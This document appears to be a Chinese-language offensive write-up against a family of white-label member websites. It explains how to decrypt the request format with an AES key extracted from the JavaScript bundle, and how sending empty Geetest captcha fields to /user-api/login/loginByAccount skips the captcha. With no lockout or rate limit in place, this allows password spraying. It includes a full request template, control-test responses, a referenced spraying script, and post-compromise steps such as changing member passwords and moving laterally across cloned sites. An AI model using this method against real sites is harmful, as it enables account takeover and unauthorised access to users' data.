# 白标站群会员登录 `/user-api/login/loginByAccount` 极验空参绕过 → 无验证码口令喷洒

> 实测记录：task#13 / finding_id=71，2026-11-03，目标 https://<TARGET>（脱敏）。

## 前置条件
1. 目标为同套白标会员站：前端 Vue + webpack，bundle 内字符串表混淆（gaga base64 变体 + 数组轮转）。
2. 从 bundle 解出 **32 字节 AES 密钥**（与 `aes_data` 解密同一把；解混淆方法见同族条目 `whitelabel-common-api-getsitesetting-unauth-aes-gcm-config-l`）。
3. 请求体 AES-256-GCM：`{"aes_data": base64url(iv12 + ciphertext + tag16)}`（base64url、无 padding）。
4. 请求头必须带齐：`version / source / business / timezone / business_code / language / content_language / device_id`，
   缺任何一个返回 `"Request forbid"`。取值照抄 bundle 默认常量（实例：version=1.0.0, source=30001002,
   business=tz, timezone=+8, business_code=30001002, language=zh-cn, content_language=zh-cn, device_id=a1b2c3d4e5f67890）。

## 报文结构
```
POST /user-api/login/loginByAccount HTTP/2
Host: <TARGET>
version: 1.0.0
source: 30001002
business: tz
timezone: +8
business_code: 30001002
language: zh-cn
content_language: zh-cn
device_id: a1b2c3d4e5f67890
Content-Type: application/json

{"aes_data":"<base64url(iv12+ct+tag16) of {"account":"admin","password":"admin123","geeCaptchaData":{"lotNumber":"","captchaOutput":"","passToken":"","genTime":""}}>"}
```

## 判据（对照实验，缺一不可）
| 输入 | 响应 | 含义 |
|---|---|---|
| 缺 `geeCaptchaData` 键 | `{"code":500,"message":"geeCaptchaData is not set"}` | 字段必填，但不校验内容非空 |
| `geeCaptchaData:{}` | `{"code":500,"message":"field \"geeCaptchaData.lotNumber\" is not set"}` | 逐字段存在性检查 |
| 四字段全为 `""` | `{"code":500,"message":"Password error"}` | **验证码被跳过，进入口令比对** |
| 四字段伪造非空值 | `{"code":500,"message":"captcha verify fail"}` | 反证：空值确实是绕过而非未挂验证码 |
| 连续 10+ 次错口令 | 每次都 `Password error` | 无验证码回退、无失败锁定、无限速 |

补充：`getGeeCaptcha` 能返回真实极验配置（clientServer=bcaptcha-botion.vccgeetest.com, captchaId=85c57ec8f67b9e0a4dcaf21b54a0db51），
说明极验本身工作正常，仅登录处该校验被空参短路。

## 脚本
见落盘 `geecaptcha_empty_bypass_spray.py`（本条目正文下方脚本）。要点：
- `login(account, password, gee)` 里 `gee` 传 `{"lotNumber":"","captchaOutput":"","passToken":"","genTime":""}`；
- 响应 `data` 若含 `aes_data` 用同一密钥解出（通常是 token / 用户信息），即命中；
- 先跑对照 A/B 再喷洒，避免把「服务端已修」误当「无验证码」。

## 关联的后续动作
命中会员会话后：可进会员中心读资料/改密（若站点同族有 account.html 类接口），或横向到 /user-api/ 下其他授权接口。
白标站群多为同一套代码，换站只需重抓 bundle 重解密钥与业务头常量，逻辑可复用。